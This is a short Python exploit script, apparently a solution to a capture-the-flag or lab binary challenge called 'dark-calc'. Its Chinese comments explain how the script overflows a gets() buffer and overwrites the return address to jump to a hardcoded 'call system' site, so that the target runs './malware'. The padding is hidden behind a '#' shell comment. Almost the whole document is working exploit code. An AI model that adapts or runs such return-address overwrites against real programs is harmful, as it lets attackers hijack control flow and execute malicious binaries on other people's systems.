#!/usr/bin/env python3
"""payload.py：利用 input 的缓冲区溢出，让 dark-calc 自己去执行 ./malware。

思路：gets 不检查长度，把 input 保存的返回地址覆盖掉。
返回地址不回 main 了，直接跳到 eval 里 system 调用前那一条
（mov edi, command_buf; call system），这样 system 跑的就是
input 里 strcpy 到 command_buf 的原始字符串。
字符串开头放 "./malware "，再用 # 把后面的填充字节注释掉，
sh 就只会执行 ./malware。
"""
import sys
import struct

p64 = lambda x: struct.pack("<Q", x)

# system 调用点：401a6b: mov edi, 0x6030d0 ; 401a70: call system
SYSTEM_SITE = 0x401A6B

# 缓冲区到返回地址的偏移是 0x18=24，前面 "./malware " 占 10 个字节
# 第 11 个字节放 #，把后面填充的 A 和地址字节都注释掉
head = b"./malware #"
payload = head + b"A" * (24 - len(head)) + p64(SYSTEM_SITE)

sys.stdout.buffer.write(payload)
